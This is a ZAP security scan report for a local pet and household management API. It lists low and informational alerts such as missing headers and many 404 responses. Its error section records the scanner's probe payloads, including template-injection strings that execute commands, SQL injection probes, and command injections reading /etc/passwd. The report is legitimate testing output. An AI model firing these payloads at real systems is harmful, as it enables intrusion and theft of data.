# ZAP Scanning Report

ZAP by [Checkmarx](https://checkmarx.com/).


## Summary of Alerts

| Risk Level | Number of Alerts |
| --- | --- |
| High | 0 |
| Medium | 0 |
| Low | 2 |
| Informational | 6 |




## Insights

| Level | Reason | Site | Description | Statistic |
| --- | --- | --- | --- | --- |
| Medium | Exceeded High | http://host.docker.internal:3299 | Percentage of responses with status code 4xx | 97 % |
| Low | Warning |  | ZAP errors logged - see the zap.log file for details | 121    |
| Low | Warning |  | ZAP warnings logged - see the zap.log file for details | 5    |
| Info | Informational | http://host.docker.internal:3299 | Percentage of responses with status code 2xx | 2 % |
| Info | Informational | http://host.docker.internal:3299 | Percentage of endpoints with content type application/problem+json | 96 % |
| Info | Informational | http://host.docker.internal:3299 | Percentage of endpoints with content type text/plain | 3 % |
| Info | Informational | http://host.docker.internal:3299 | Percentage of endpoints with method GET | 2 % |
| Info | Informational | http://host.docker.internal:3299 | Percentage of endpoints with method PATCH | 7 % |
| Info | Informational | http://host.docker.internal:3299 | Percentage of endpoints with method POST | 89 % |
| Info | Informational | http://host.docker.internal:3299 | Count of total endpoints | 1,609    |







## Alerts

| Name | Risk Level | Number of Instances |
| --- | --- | --- |
| Cross-Origin-Resource-Policy Header Missing or Invalid | Low | 3 |
| Unexpected Content-Type was returned | Low | 5 |
| A Client Error response code was returned by the server | Informational | 1602 |
| Non-Storable Content | Informational | Systemic |
| Sec-Fetch-Dest Header is Missing | Informational | Systemic |
| Sec-Fetch-Mode Header is Missing | Informational | Systemic |
| Sec-Fetch-Site Header is Missing | Informational | Systemic |
| Sec-Fetch-User Header is Missing | Informational | Systemic |




## Alert Detail



### [ Cross-Origin-Resource-Policy Header Missing or Invalid ](https://www.zaproxy.org/docs/alerts/90004/)



##### Low (Medium)

### Description

Cross-Origin-Resource-Policy header is an opt-in header designed to counter side-channels attacks like Spectre. Resource should be specifically set as shareable amongst different origins.

* URL: http://host.docker.internal:3299/api/auth/me
  * Node Name: `http://host.docker.internal:3299/api/auth/me`
  * Method: `GET`
  * Parameter: `Cross-Origin-Resource-Policy`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households`
  * Method: `GET`
  * Parameter: `Cross-Origin-Resource-Policy`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/invitations
  * Node Name: `http://host.docker.internal:3299/api/invitations`
  * Method: `GET`
  * Parameter: `Cross-Origin-Resource-Policy`
  * Attack: ``
  * Evidence: ``
  * Other Info: ``


Instances: 3

### Solution

Ensure that the application/web server sets the Cross-Origin-Resource-Policy header appropriately, and that it sets the Cross-Origin-Resource-Policy header to 'same-origin' for all web pages.
'same-site' is considered as less secured and should be avoided.
If resources must be shared, set the header to 'cross-origin'.
If possible, ensure that the end user uses a standards-compliant and modern web browser that supports the Cross-Origin-Resource-Policy header (https://caniuse.com/mdn-http_headers_cross-origin-resource-policy).

### Reference


* [ https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Cross-Origin-Embedder-Policy ](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Cross-Origin-Embedder-Policy)


#### CWE Id: [ 693 ](https://cwe.mitre.org/data/definitions/693.html)


#### WASC Id: 14

#### Source ID: 3

### [ Unexpected Content-Type was returned ](https://www.zaproxy.org/docs/alerts/100001/)



##### Low (High)

### Description

A Content-Type of text/html was returned by the server.
This is not one of the types expected to be returned by an API.
Raised by the 'Alert on Unexpected Content Types' script

* URL: http://host.docker.internal:3299
  * Node Name: `http://host.docker.internal:3299`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://host.docker.internal:3299/
  * Node Name: `http://host.docker.internal:3299/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://host.docker.internal:3299/1696645823925902347
  * Node Name: `http://host.docker.internal:3299/1696645823925902347`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://host.docker.internal:3299/2743401789797089615
  * Node Name: `http://host.docker.internal:3299/2743401789797089615`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api
  * Node Name: `http://host.docker.internal:3299/api`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``


Instances: 5

### Solution



### Reference




#### Source ID: 4

### [ A Client Error response code was returned by the server ](https://www.zaproxy.org/docs/alerts/100000/)



##### Informational (High)

### Description

A response code of 422 was returned by the server.
This may indicate that the application is failing to handle unexpected input correctly.
Raised by the 'Alert on HTTP Response Code Error' script

* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/members/%257BuserId%257D
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/members/{userId}`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/members/%257BuserId%257D/
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/members/{userId}/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/
  * Node Name: `http://host.docker.internal:3299/api/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/4832030710378822295
  * Node Name: `http://host.docker.internal:3299/api/4832030710378822295`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth
  * Node Name: `http://host.docker.internal:3299/api/auth`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/
  * Node Name: `http://host.docker.internal:3299/api/auth/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/1676770086070282563
  * Node Name: `http://host.docker.internal:3299/api/auth/1676770086070282563`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/actuator/health
  * Node Name: `http://host.docker.internal:3299/api/auth/actuator/health`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/auth/me/
  * Node Name: `http://host.docker.internal:3299/api/auth/me/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup
  * Node Name: `http://host.docker.internal:3299/api/backup`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/
  * Node Name: `http://host.docker.internal:3299/api/backup/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/4281656882332076752
  * Node Name: `http://host.docker.internal:3299/api/backup/4281656882332076752`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/export
  * Node Name: `http://host.docker.internal:3299/api/backup/export`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/backup/export/
  * Node Name: `http://host.docker.internal:3299/api/backup/export/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/
  * Node Name: `http://host.docker.internal:3299/api/households/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/705876309626594928
  * Node Name: `http://host.docker.internal:3299/api/households/705876309626594928`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/8215857024664104843
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/8215857024664104843`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/members
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/members`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/members/
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/members/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/members/7191979183914472193
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/members/7191979183914472193`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/pets%3Fq=q&species=
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/pets (q,species)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/pets/
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/pets/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/invitations/
  * Node Name: `http://host.docker.internal:3299/api/invitations/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/invitations/560641072924525069
  * Node Name: `http://host.docker.internal:3299/api/invitations/560641072924525069`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/invitations/%257BhouseholdId%257D
  * Node Name: `http://host.docker.internal:3299/api/invitations/{householdId}`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/invitations/%257BhouseholdId%257D/
  * Node Name: `http://host.docker.internal:3299/api/invitations/{householdId}/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/invitations/%257BhouseholdId%257D/2066879092200472481
  * Node Name: `http://host.docker.internal:3299/api/invitations/{householdId}/2066879092200472481`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets%3Fq=q&species=
  * Node Name: `http://host.docker.internal:3299/api/pets (q,species)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/
  * Node Name: `http://host.docker.internal:3299/api/pets/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/1216883997945560557
  * Node Name: `http://host.docker.internal:3299/api/pets/1216883997945560557`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/6276528467935069344
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/6276528467935069344`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/dashboard
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/dashboard`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/dashboard/
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/dashboard/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/4376891733673937551
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/4376891733673937551`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("#set($engine=\"\")\n#set($proc=$engine.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"sleep 15\"))\n#set($null=$proc.waitFor())\n${null}")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("#{%x(sleep 15)}")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("#{global.process.mainModule.require('child_process').execSync('sleep 15').toString()}")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}\\")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("${__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("'")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("'(")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("';print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var='")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("+response.write({0}*{1})+")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("5;URL='https://8225419074784479462.owasp.org'")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("5;URL='https://8225419074784479462.owasp.org/?John Doe'")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("8225419074784479462.owasp.org")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()(";")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()(";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("<!--")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("<!--#EXEC cmd=\"dir \\\"-->")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("<!--#EXEC cmd=\"ls /\"-->")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("<")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"sleep 15\") }")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("<%= global.process.mainModule.require('child_process').execSync('sleep 15').toString()%>")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("<%=%x(sleep 15)%>")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("<xsl:value-of select=\"document('http://host.docker.internal:22')\"/>")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("<xsl:value-of select=\"php:function('exec','erroneous_command 2>&amp;1')\"/>")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/>")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("<xsl:variable name=\"rtobject\" select=\"runtime:getRuntime()\"/>\n<xsl:variable name=\"process\" select=\"runtime:exec($rtobject,'erroneous_command')\"/>\n<xsl:variable name=\"waiting\" select=\"process:waitFor($process)\"/>\n<xsl:value-of select=\"$process\"/>")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe AND 1=1 -- ")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe AND 1=2 -- ")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe OR 1=1 -- ")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe UNION ALL select NULL -- ")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe&cat /etc/passwd&")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe&type %SYSTEMROOT%\\win.ini")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe' AND '1'='1' -- ")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe' AND '1'='2' -- ")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe' OR '1'='1' -- ")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe' UNION ALL select NULL -- ")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe'")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe'&cat /etc/passwd&'")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe'&type %SYSTEMROOT%\\win.ini&'")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe'(")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe') UNION ALL select NULL -- ")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe';cat /etc/passwd;'")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe';get-help")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe'|type %SYSTEMROOT%\\win.ini")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe) UNION ALL select NULL -- ")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe;")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe;cat /etc/passwd;")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe;get-help #")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe;get-help")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId} ()("John Doe\" UNION ALL select NULL -- ")`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
